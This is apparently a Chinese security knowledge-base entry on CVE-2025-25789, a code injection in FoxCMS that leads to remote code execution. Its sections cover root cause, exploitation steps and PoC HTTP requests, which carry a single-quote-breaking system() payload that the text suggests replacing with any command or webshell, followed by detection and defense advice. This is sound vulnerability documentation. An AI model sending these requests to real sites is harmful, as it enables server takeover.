---
id: web-php-rce-foxcms-sitemap-config-write-include-rce
title: FoxCMS 后台 Sitemap 设置值未转义写入 config/cfg/sitemap.php：单引号闭合注入 system()，include 配置时 RCE（CVE-2025-25789）
type: scenario
domain: web
path: web/php/rce
technique: foxcms-sitemap-config-value-php-code-injection
tags:
- php
- foxcms
- cms
- thinkphp
- file-write
- code-injection
- config
- rce
- backend
- cve-2025-25789
cve:
- CVE-2025-25789
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1044
  verified_at: '2026-12-10T14:54:46+08:00'
  notes: 已对照原文与12张图片核对；Sitemap保存时set_php_arr将frequency等值原样拼接写入config/cfg/sitemap.php，单引号闭合注入system，handUpdate触发xn_cfg后Config::parse的include $file执行，图5计算器弹出、图7写入内容、图9直接访问404、图12 include命中均一致；CVE-2025-25789与原文标题一致；FoxCMS v1.2.5仅测试环境版本未填affected_versions；dedup候选为其他产品配置写入卡，非同一条链
url: /docs/web/php/rce/web-php-rce-foxcms-sitemap-config-write-include-rce/
draft: false
kb_aliases:
- CVE-2025-25789
- FoxCMS sitemap RCE
- FoxCMS 后台 getshell
- set_php_arr 代码注入
- 配置写入 getshell
- frequency 参数注入
---

## 一句话结论

FoxCMS 后台「Sitemap 设置」保存时把用户提交的 `frequency` 等字段原样拼接进 `config/cfg/sitemap.php`（`'$key' => '$val',` 不做任何转义）；提交 `frequency=a',system('calc'),'a` 即可闭合单引号、在配置文件中插入 PHP 代码，随后任意触发配置加载（如 Sitemap 更新接口）时 ThinkPHP 的 `Config::parse()` 用 `include $file` 载入该文件，注入的代码以 Web 进程权限执行。对应 CVE-2025-25789。

## 原理

- **写入点**：后台 `Sitemap::index()`（Ajax 保存）把 `filter`、`sitemap_type`、`frequency`、`level` 参数覆盖进 `$sitemap` 数组后调用 `set_php_arr(config_path('cfg'), 'sitemap.php', $sitemap)`。
- **拼接无转义**：`set_php_arr()` 用字符串拼接生成配置文件：
  ```php
  $str = "<?php\r\nreturn [\r\n";
  foreach ($saveData as $key => $val) {
      $str .= "\t'$key' => '$val',";
      $str .= "\r\n";
  }
  $str .= '];';
  file_put_contents($phpfile, $str);
  ```
  `$val` 直接夹在单引号里，没有 `var_export`/转义/白名单。攻击者值 `a',system('calc'),'a` 使生成内容变为 `'frequency' => 'a',system('calc'),'a',`——单引号闭合后 `system('calc')` 成为真正的 PHP 代码，末尾 `'a'` 再开一个字符串，语法保持完整。
- **触发点**：`Sitemap::handUpdate()` 校验 `type` 属于 `xml/txt/html` 后调用 `generateSitemap()`；后者一进来就 `$sitemap = xn_cfg("sitemap")` → ThinkPHP `Config::load('cfg/sitemap')` → `parse()` 中 `case 'php': $config = include $file;`。`include` 会执行文件中的任意 PHP 代码，`system('calc')` 在配置加载阶段执行。其他任何读取 sitemap 配置的请求同样会触发。
- **为什么不能直接访问配置文件**：直接请求 `/config/cfg/sitemap.php` 返回 404（该路径不在 Web 可执行入口，或服务器/框架拦截），所以必须走「应用内部 include」这一间接路径；这也解释了攻击者全局搜索文件名无果后改用 `handUpdate` 触发。
- **边界**：需要后台管理员会话（原文为登录后台后操作）；配置文件目录必须可写（安装检测显示 `/config` 可写）。原文环境调试路径显示为 FoxCMS v1.2.5（测试环境版本，未作为受影响区间声明）。

## 触发条件

- 攻击者持有 FoxCMS 后台管理员会话（后台入口带随机后缀）。
- `config/cfg` 目录对 Web 进程可写（默认安装即可写）。
- 后台 Sitemap 设置接口可用（Ajax 保存），且 Sitemap 更新/查看功能会加载该配置（默认存在）。
- 应用未对配置值做转义或白名单（该版本默认实现）。

## 利用步骤

1. 登录后台，打开 Sitemap 设置页获取会话与后台入口（形如 `/index.php/admin<随机>/Sitemap/index.html?columnId=<n>`）。
2. 提交恶意设置（Ajax POST），把 `frequency` 设为 Payload：
   `frequency=a',system('calc'),'a`（其余字段保持正常值，确保保存成功）。
3. 确认写入：查看/调试 `config/cfg/sitemap.php`，内容应出现 `'frequency' => 'a',system('calc'),'a',`。
4. 触发加载：POST `Sitemap/handUpdate`，body `type=xml`；`generateSitemap → xn_cfg('sitemap') → Config::parse → include` 执行注入代码。
5. 将 `system('calc')` 替换为任意命令/WebShell 写入代码；授权环境验证后清理配置与文件。

## PoC

```http
POST /index.php/admin<random>/Sitemap/index HTTP/1.1
Host: <target>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

filter=hide_column%2Couter_model%2C&sitemap_type=xml%2Chtml%2C&frequency=a',system('calc'),'a&level=1.0%2C0.3%2C0.2%2C
```

写入后的配置文件内容（片段）：

```php
<?php
return [
    'filter' => 'hide_column,outer_model,',
    'sitemap_type' => 'xml,html,',
    'frequency' => 'a',system('calc'),'a',
    'level' => '1.0,0.3,0.2,',
];
```

```http
POST /index.php/admin<random>/Sitemap/handUpdate HTTP/1.1
Host: <target>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

type=xml
```

触发链：`handUpdate → generateSitemap → xn_cfg('sitemap') → Config::load('cfg/sitemap') → parse() → include config/cfg/sitemap.php → system('calc')`。

## 变体与关联

- 与 [[web-php-rce-foxcms-taglib-id-code-injection]]（CVE-2025-29306）对比：同产品不同漏洞，那条是模板标签 `id` 参数拼进编译模板；本卡是后台配置值写入 PHP 配置文件后被 `include` 执行。
- 与 [[web-php-rce-seacms-admin-config-mark-quote-escape-inversion-php-write]] 对比：同属「后台配置保存 → 写入 PHP 配置文件 → 包含执行」，SeaCMS 靠 addslashes 与删引号造成转义反转，本卡是完全没有转义的直接字符串拼接，利用更直接。
- 变体：凡「后台设置项值被拼进 `<?php return [...]` 配置文件」的功能都可用同样思路注入；注意点号/逗号/括号等字符是否被 WAF 或参数解析截断，必要时对 payload 做 URL 编码。
- 关联：ThinkPHP `Config::load/parse` 的 `include $file` 是常见触发器；写配置类漏洞的另一分支是写入模板/缓存文件。

## 检测与防御

- 检测：`config/cfg/*.php` 中出现非预期的函数调用/分号/反引号等代码特征（正常配置只有 `'key' => 'value',` 结构）；后台 Sitemap 保存请求中 `frequency`、`level` 等字段含引号、括号；配置目录文件被 Web 进程修改的审计事件。
- 防御：写配置用 `var_export()`/`json_encode()` 生成，绝不字符串拼接；对配置值做类型与白名单校验（frequency 只允许 always/hourly/daily/weekly/monthly/yearly/never）；配置目录设置不可写或移出 Web 根；后台敏感操作增加二次校验与审计。
